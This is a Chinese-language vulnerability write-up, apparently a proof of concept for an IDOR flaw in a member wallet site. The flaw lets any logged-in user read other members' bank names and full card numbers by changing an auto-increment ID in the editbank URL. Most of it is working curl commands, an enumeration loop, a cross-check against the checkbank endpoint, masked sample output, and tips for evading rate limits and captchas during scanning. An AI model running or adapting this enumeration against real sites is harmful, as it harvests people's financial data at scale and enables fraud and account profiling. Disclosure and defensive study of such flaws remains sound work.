# 会员银行卡编辑页 IDOR：改 path 里的自增 id 即读他人开户行 + 完整卡号

## 0. 结论

仅需**任意普通会员会话**（自建账号即可），`GET /mobile/wallet/editbank/id/{n}` 对自增主键
不校验归属，可遍历读取全站他人的**开户行名称 + 完整银行卡号**。同一份记录在
`POST /mobile/wallet/checkbank` 下被 uid 条件挡住，两相对照即可证明 editbank 缺的是
**归属校验**，而不是数据不存在。

## 1. 前置条件

- 任意可登录的普通会员账号（本例用自建账号 `POST /signin` 登录，需一次性 `__token__`）。
- 登录后 `Set-Cookie: token=<HS256 JWT>`，`sub` = 自身 uid。
- 串行请求，间隔 ≥1.2s；不走代理（`curl -sk --noproxy '*'` 或 `requests(trust_env=False)`）。
- 自身 bank_id 取值空间：从 `/mobile/wallet/bindcard` 列表页的
  `onclick="window.location.href='/mobile/wallet/editbank/id/<id>'"` 摘取。

## 2. 复现

```bash
H='https://<target>'; T='<JWT>'

# 2.0 登录取会话
curl -sk --noproxy '*' -c jar -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'mobile=<self_mobile>&password=<self_pass>&__token__=<one-shot>' "$H/signin"
#   → {"code":200,"msg":"登陆成功","url":"/index/index"}

# 2.1 基线：自身银行卡列表 → 拿自己的 bank_id
curl -sk --noproxy '*' -b jar "$H/mobile/wallet/bindcard"
#   页面 HTML 中形如 onclick="window.location.href='/mobile/wallet/editbank/id/1761'"

# 2.2 自身记录（对照组）
curl -sk --noproxy '*' -b jar "$H/mobile/wallet/editbank/id/<own_id>"
#   200 / ~6656B，页面内：
#   <input type="text" name="bankname" value="<开户行>"/>
#   <input type="text" name="banknum"  value="6228********1447"/>

# 2.3 只改 id，同一 Cookie（核心验证）
for i in 5 10 100 300 400 500 1000 1500 3000; do
  printf 'id=%-5s ' "$i"
  curl -sk --noproxy '*' -b jar "$H/mobile/wallet/editbank/id/$i" \
    | grep -oE 'name="(bankname|banknum)" value="[^"]*"' | tr '\n' ' '; echo
  sleep 1.2
done
```

结果形态（同一 URL 仅改 id，均为 200 / 6656B，回填不同自然人的卡）：

```
id=5     开户行=中国工商银行       banknum=6212********8986
id=100   开户行=中国农业银行       banknum=6228********3674
id=300   开户行=中国邮政储蓄银行   banknum=6221********8870
id=400   开户行=中国建设银行       banknum=6217********0409
id=500   开户行=农村信用社         banknum=6231********0016
id=1000  开户行=中国农业银行       banknum=6228********1447
id=3000  开户行=中国农业银行       banknum=6228********0079
```

（上述卡号已脱敏；命中判据只看「banknum ≠ 本人卡」且随 id 变化。）

## 3. 判据（决定性：同主键两接口对照）

```bash
# 同一 id=1000，换到 checkbank
curl -sk --noproxy '*' -b jar -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'id=1000&zhtype=1' "$H/mobile/wallet/checkbank"
#   → 200 {"code":false,"msg":"银行卡信息不存在"}

# 对照：自己的 id
curl -sk --noproxy '*' -b jar -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'id=<own_id>&zhtype=1' "$H/mobile/wallet/checkbank"
#   → 200 {"code":true,"msg":"success","data":{"id":<own_id>,"uid":<self_uid>,
#         "bankname":"...","openbank":"...","banknum":"...","zhtype":1,...}}
```

成立条件（三条齐）：

1. `editbank` 对非自身 id 仍 200 且回填 `bankname` / `banknum`（内容随 id 变化，互不相同）；
2. 同一 id 在 `checkbank` 返回「银行卡信息不存在」→ 记录**存在**，只是被 uid 条件过滤；
3. `checkbank` 对自身 id 返回 `code:true` 且 `data.uid` = 自身 uid ⇒ 两接口查同一张表、
   差异只在 editbank 少了归属条件。

> 若 checkbank 也对任意 id 返回 `code:true`，则说明 checkbank 同样越权（影响面更大，
> 但本条结论仍成立）；若 editbank 对非自身 id 返回空值/302/500，则本条不成立（见第 5 节）。

## 4. 影响

- `bank_id` 为**全局自增**（实例中自身卡即占 1761~1776 连续段），可从 1 抽样到当前最大值，
  规模化导出全站会员的**开户行 + 完整银行卡号**（强 PII / 金融账号）。
- 受限因素：页面里的 `realname` 恒为**会话用户自己的姓名**且 `disabled`（取自会员资料），
  因此被越权带出的只有 `bankname` + `banknum` 两项，不含他人姓名。
- 组合风险：卡号 + 开户行可用于社工/转账欺诈画像、撞库其他平台；若同站还有提现/绑卡写接口
  与 editbank 共用同一主键且同样无归属校验，则有资金侧改绑风险（未验证，不在本条主张范围内）。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 302 → /signin | 会话失效；或该实例已修（对 editbank 加了登录/归属校验）→ 本条不成立 |
| 任意 id 都回同一份数据 / 空表单 | 可能有归属校验或模板把值清空 → 用 2~3 个 id 与自身 id 交叉确认 |
| 200 但页面结构不同 | 站点改版：先抓一次自身 `bindcard` + `editbank`，按实际字段名（`bankname`/`banknum`/`openbank`）取值 |
| 只有部分 id 有数据 | 正常（实测 34 采样 28 命中）；判据是命中样本的卡号与本人不同，不依赖连续性 |
| 429 / 验证码 / 连接被断 | 降到 ≥1.2s 串行、缩小采样量，不要并发扫 |

## 6. 检索词

IDOR、水平越权、水平访问控制验证、银行卡、banknum、editbank、checkbank、钱包、
ThinkPHP、自增 id、PII、遍历、会员系统、归属校验缺失